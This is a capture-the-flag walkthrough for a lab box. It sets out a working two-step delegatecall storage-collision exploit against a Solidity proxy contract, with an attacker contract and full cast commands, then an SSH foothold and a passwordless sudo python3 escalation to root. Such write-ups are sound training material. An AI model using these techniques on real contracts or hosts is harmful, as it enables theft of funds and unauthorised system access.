# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -t ctf-boxes/ledgerfall-veteran-delegateslot:latest -f docker/Dockerfile .`,
running it with a test `CTF_SECRET`, and solving each flag against
that live container. No flag below was read off disk as a shortcut --
each was obtained via the technique described.

## Before you start

Build and run the box per the main [README](README.md#running-it).
`GET /` on port `8547` gives you both the deployed `VaultProxy`
address and the original `RateLibrary` address, the full Solidity
source for both contracts, and ten pre-funded dev accounts (private
keys included) -- use any of `[1]`-`[9]` as your own wallet.

## Flags 1 & 2 -- recon + source-read freebies

```
$ curl http://<host>:8547/
== Ledgerfall Labs -- Case 4: VaultProxy ==
...
$ curl http://<host>:8547/flags
{"1":"HLC{616665b8ef}","2":"HLC{15881622ef}", "3":"locked -- ...", ...}
```

## Flag 3 -- redirect `rateLibrary` via the storage collision

`VaultProxy.setRate` delegatecalls into `rateLibrary`. `delegatecall`
runs the target's code against the **caller's** storage, slot for
slot -- and `RateLibrary.setRate` writes to what it thinks is its own
`exchangeRate` at slot 0. In `RateLibrary` alone that's harmless (slot
0 *is* `exchangeRate` there). But `VaultProxy`'s own slot 0 is
`rateLibrary` itself, not `exchangeRate` -- so calling `setRate`
*through the proxy* overwrites `rateLibrary` with whatever value you
pass in, reinterpreted as an address:

```
$ cast --to-uint256 <your target address>
0x0000000000000000000000008464135c8f25da09e49bc8782676a84730c318bc
```

First deploy your own "library" -- any contract works here, since all
you need for this first call is for the *value* written to slot 0 to
be an address you control. Deploy it, then call the real proxy's
`setRate` with that address encoded as a `uint256`:

```
$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    <VaultProxy address> "setRate(uint256)" \
    0x0000000000000000000000008464135c8f25da09e49bc8782676a84730c318bc
status               1 (success)

$ cast call --rpc-url http://<host>:8545 <VaultProxy address> "rateLibrary()(address)"
0x8464135c8F25Da09e49BC8782676a84730C318bC

$ curl http://<host>:8547/flags
{"3":"HLC{b62911cb90}", ...}
```

## Flags 4 & 5 -- land on `owner` via the redirected library

`rateLibrary` now points at your own contract. For the *next* call to
land on `owner` (proxy slot 2) instead of somewhere meaningless, your
library needs the SAME storage layout shape as the proxy up to that
slot, with a `setRate` that writes the new value there directly:

```solidity
// Evil.sol
contract EvilLibrary {
    address public slot0;  // aligns with VaultProxy.rateLibrary
    address public slot1;  // aligns with VaultProxy.backupLibrary
    address public owner;  // aligns with VaultProxy.owner (slot 2)
    function setRate(uint256 _val) public {
        owner = address(uint160(_val));
    }
}
```

Deploy it, redirect `rateLibrary` to it (the call in flag 3 above),
then call `setRate` again with your own address -- this time the
delegatecall executes *your* `setRate`, which writes straight into
the proxy's `owner` slot:

```
$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    <VaultProxy address> "setRate(uint256)" \
    0x00000000000000000000000070997970c51812dc3a010c7d01b50e0d17dc79c8

$ cast call --rpc-url http://<host>:8545 <VaultProxy address> "owner()(address)"
0x70997970C51812dc3A010C7d01b50e0d17dc79C8

$ curl http://<host>:8547/flags
{"1":"HLC{616665b8ef}","2":"HLC{15881622ef}","3":"HLC{b62911cb90}",
 "4":"HLC{4c544a4274}","5":"HLC{eaa71a0382}"}
```

## Flag 6 -- SSH foothold

```
$ ssh svc_proxy@<host> -p 22
(password: Slot-Collide-3!  -- the deploy account's own password,
 reused here per entrypoint.sh's in-universe lesson about reuse)
$ cat ~/user.txt
HLC{73f5450607}
```

## Flag 7 -- notes.txt

```
$ cat ~/notes.txt
To-do:
- Stop reusing the VaultProxy deploy account's password for this shell
  account's own login.
- Ops gave me passwordless sudo on 'python3' ages ago so I could run
  one-off log-rotation scripts without bugging IT for root. Never got
  around to asking for anything narrower.

Flag 7: HLC{8ece34e9da}
```

## Flags 8-10 -- GTFOBins privesc via `python3`

`sudo -l` confirms the clue: passwordless `sudo` on `/usr/bin/python3`.
Python's own interpreter is a textbook GTFOBins entry -- `sudo
python3 -c '...'` runs arbitrary code as root:

```
$ sudo python3 -c 'print(open("/var/log/ledgerfall_ops.log").read())'
[ops] VaultProxy flagged for the independent audit after the mismatched
      delegatecall storage layout was spotted in a routine code read
[ops] svc_proxy password unchanged since provisioning

Flag 8: HLC{760b6cf7ee}

$ sudo python3 -c 'print(open("/root/audit_notes.txt").read())'
This contract was flagged for the independent audit the moment Wren's
engagement started. Nobody got to it before you did.

Flag 9: HLC{074970f5e6}

$ sudo python3 -c 'print(open("/root/root.txt").read())'
HLC{1b121a5332}
```

All 10 flags obtained, end to end: a two-step delegatecall storage
collision on `VaultProxy` gets you contract ownership (flags 1-5),
then the SSH foothold and a `sudo python3` GTFOBins privesc gets you
root (flags 6-10).
